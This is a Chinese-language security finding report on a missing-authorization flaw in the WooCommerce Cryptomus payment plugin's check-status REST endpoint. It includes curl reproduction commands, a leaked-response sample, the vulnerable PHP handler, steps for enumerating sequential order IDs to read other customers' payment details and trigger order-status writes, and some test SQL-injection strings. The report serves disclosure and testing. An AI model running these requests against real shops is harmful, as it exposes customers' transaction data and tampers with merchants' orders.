# WooCommerce Cryptomus 支付插件 POST /wp-json/cryptomus-pay/check-status：零鉴权读他人订单支付详情 + 零鉴权写订单状态

> 本条合并同入口的**两个独立影响面**：
> - 读（finding 866）：匿名读他人订单金额/币种/txid/收款地址 + 自增 order_id 可枚举；
> - 写（finding 887）：匿名触发服务端用商户 API 拉取该单支付记录并对本地 WooCommerce 订单执行 `set_status()` + `save()`。

## 一句话
Cryptomus 支付插件注册的 REST 路由 `cryptomus-pay/check-status` **既无鉴权也无订单归属校验**：
匿名传一个自增 `order_id`，即返回该订单的金额、币种、支付状态、**链上 txid、收款地址、付款币种**与创建时间；
同时该 handler 会用商户 API KEY 向 Cryptomus 查询后**写回本地订单状态**（`set_status()` + `save()`），
即匿名者可批量重同步/改写全站订单状态、复活已取消订单并触发 completed 钩子（发卡钩子），每次调用还消耗商户 API 配额。

## 前置条件
- WordPress + WooCommerce 且安装 Cryptomus 支付插件（`/wp-content/plugins/cryptomus/`）
- 无需任何账号 / Cookie / API Key / order_key，**纯匿名可用**
- 建议直连源站（`curl -4 --noproxy '*'`）；走代理易被边缘层改写，造成假阴性
- 一个自增 order_id 区间（从 1 或近期订单号附近开始）

## 复现
```bash
B=https://<target>
# 1) 可达性：插件未装/路由不存在 → 404 rest_no_route
curl -sk -4 --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"order_id":"1"}' "$B/wp-json/cryptomus-pay/check-status"

# 2) 命中（读）：任一真实订单
curl -sk -4 --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"order_id":"<订单号>"}' "$B/wp-json/cryptomus-pay/check-status"
```
响应形态（实测）：
```json
{"uuid":"<uuid>","order_id":"19804","amount":"79.13","payment_amount":"0.00107706",
 "payment_amount_usd":"82.40000000","payer_currency":"BTC","currency":"USD","network":"btc",
 "address":"bc1...","txid":"<txid>","payment_status":"paid","status":"paid","is_final":true,
 "created_at":"2026-09-13T13:51:00+03:00"}
```

## 写面（无鉴权状态写入）— 代码路径
```php
function check_payment_status(WP_REST_Request $request) {
    $order_id = $request->get_param('order_id');
    $result   = $gateway->payment->info(['order_id' => $order_id]);   // 用商户 API KEY 查 Cryptomus
    $orderArray = explode('_', $order_id);
    $order = wc_get_order(end($orderArray));                          // 取任意本地订单
    $all = all_items_downloadable_and_virtual($order);
    $order->set_status(PaymentStatus::convertToWooCommerceStatus($result['payment_status'], $all));  // ← 写
    $order->save();                                                   // ← 落库
    return new WP_REST_Response($result, 200);
}
register_rest_route('cryptomus-pay','/check-status',
  ['methods'=>'POST','permission_callback'=>'__return_true']);        // 无任何鉴权
```

**落点判定手法（关键对照，不用真去写他人订单）**：
传一个取不到本地订单的 id（如 `20411abc` / `wc_order_xxx` / `["20411"]`）→ **500**
`Uncaught Error: Call to a member function get_items() on bool`，
说明崩溃点在 `all_items_downloadable_and_virtual($order)` 这一行；
反过来任一真实订单返回 200，就必然已经走过该行并继续执行到 `set_status()` + `save()`。
⇒ 「匿名请求可对他人订单完成状态写入」成立，**写入值由 Cryptomus 侧记录决定，验证者不可控**。

## 判据（四条同时做，缺一易误判）
1) **正样本**：匿名 200 + 上述 JSON，`payment_status` 可取 paid / cancel 等。
2) **归属对照**：同一 order_id 打 WooCommerce 官方接口
   `GET $B/wp-json/wc/store/v1/order/<id>` → 403
   `{"code":"woocommerce_rest_invalid_user","message":"This order belongs to a different customer."}`
   ⇒ 该单确属第三方顾客，而 check-status 照样返回其支付数据 = 缺失访问控制。
3) **可枚举**：连续传不同自增 order_id（存在 → 200 各自 amount/status；无 Cryptomus 记录 → 500），构成可靠二分。
4) **写面落点**：不存在的/非 WooCommerce id → 500 `get_items() on bool`；真实 id → 200（已过写入行）。

## 已做的阴性核验（别越界主张）
- 回调端点 `/wp-json/cryptomus-webhook/<uuid>` 任意 body → `{"success":false,"error":"Invalid signature"}`，有验签，**不能**伪造支付成功。
- 无法借本接口把未付款订单伪造成 paid：状态值来自服务端向 api.cryptomus.com 的查询结果（自建单全程 `payment_status: "check"`、`is_final: false`、`payment_amount: null`）。
- WooCommerce Store API 订单内容访问控制正常（仅 key 无 email → 401 invalid_billing_email；仅 email 无 key → 401 invalid_order；用本会话 key 读他人单 → 403），兑换码/卡号**未**经此接口泄露。
- `order_id` 传 `19900'` / `OR 1=1` / `SLEEP(3)` / `19900,20000` 全部 500，无真假二态、无时延线性 → **不作注入结论**。
- 他人在 WC 侧的状态无法直接读取（Store API 对他人订单 403），故状态跳变属代码路径坐实 + 副作用推断，需诚实标注。

## 失败时的常见原因
- 404 `rest_no_route` → 插件未装或 REST 路由被安全插件禁用；先 `GET /wp-json/` 看是否有 `cryptomus-pay` 命名空间。
- 全部 500 → 目标所有订单都没走 Cryptomus；换一个确认由 Cryptomus 支付的订单号。
- 000 / TLS 错误 → 走了代理；加 `--noproxy '*'` 并强制 `-4`。
- 全部 401/403 → 该路由已加鉴权（已修复），本条不成立。

## 影响边界
- 读：支付侧数据（金额、txid、收款地址、状态），不含交付内容（兑换码/卡号）；价值在测绘真实交易规模与链上收款流水。
- 写：未鉴权状态写入是全站级副作用——可批量重同步、复活已取消订单、触发 completed 钩子（发卡钩子）、消耗商户 API 配额。
- 合规：只在自有订单上验证；对他人订单只做幂等重同步（选已 paid 的单），不做破坏性写。